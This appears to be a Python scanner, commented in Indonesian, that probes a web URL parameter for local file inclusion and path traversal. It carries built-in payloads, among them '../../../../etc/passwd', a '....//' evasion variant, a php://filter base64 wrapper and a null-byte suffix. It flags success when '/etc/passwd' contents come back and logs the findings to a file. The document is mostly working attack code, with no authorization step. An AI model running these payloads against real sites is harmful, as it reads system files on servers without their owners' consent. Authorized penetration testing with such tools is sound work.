import urllib.request
import urllib.error
import os
from datetime import datetime

# Pastikan folder doc ada
os.makedirs("doc", exist_ok=True)

def ambil_payload():
    try:
        with open("dot/payload_lfi.txt", "r", encoding="utf-8") as f:
            return [baris.strip() for baris in f if baris.strip()]
    except:
        return [
            "../../../../etc/passwd",
            "../../../../etc/hosts",
            "....//....//....//etc/passwd",
            "php://filter/convert.base64-encode/resource=index",
            "/etc/passwd%00"
        ]

def cek(url):
    if "?" not in url:
        print("❌ Wajib sertakan parameter, contoh: ?page=index")
        return

    payloads = ambil_payload()
    temuan = []
    print(f"\nTotal payload diuji: {len(payloads)}")
    print("-" * 40)

    for p in payloads:
        try:
            alamat = f"{url}{p}"
            print(f"Uji: {p}")
            res = urllib.request.urlopen(alamat, timeout=6)
            isi = res.read().decode("utf-8", errors="ignore").lower()

            if "root:x:" in isi or "127.0.0.1" in isi or "daemon:x:" in isi:
                print(f"✅ RENTAN LFI! Bisa baca file sistem: {p}")
                temuan.append(f"Berhasil: {p}")
                break
            elif res.status == 200 and len(isi) > 100:
                print(f"⚠️  Ada respons, belum pasti: {p}")
                temuan.append(f"Perlu verifikasi: {p}")

        except urllib.error.HTTPError as e:
            if e.code == 404:
                print(f"❌ Tidak ditemukan: {p}")
            else:
                print(f"⚠️  Kode {e.code}: {p}")
        except Exception:
            print(f"❌ Gagal uji: {p}")

    if not temuan:
        print("\n❌ Tidak ditemukan celah LFI/Path Traversal dasar.")
        temuan.append("Tidak ditemukan celah dasar")

    simpan_hasil(url, temuan)

def simpan_hasil(url, temuan):
    lokasi = "doc/hasil_lfi.txt"
    with open(lokasi, "a", encoding="utf-8") as f:
        f.write(f"\nWaktu: {datetime.now().strftime('%d-%m-%Y %H:%M:%S')}\n")
        f.write(f"Target URL: {url}\n")
        f.write("Hasil Deteksi LFI/Path Traversal:\n")
        for t in temuan:
            f.write(f"- {t}\n")
        f.write("-" * 50 + "\n")
    print(f"\n✅ Hasil otomatis disimpan ke: {lokasi}")
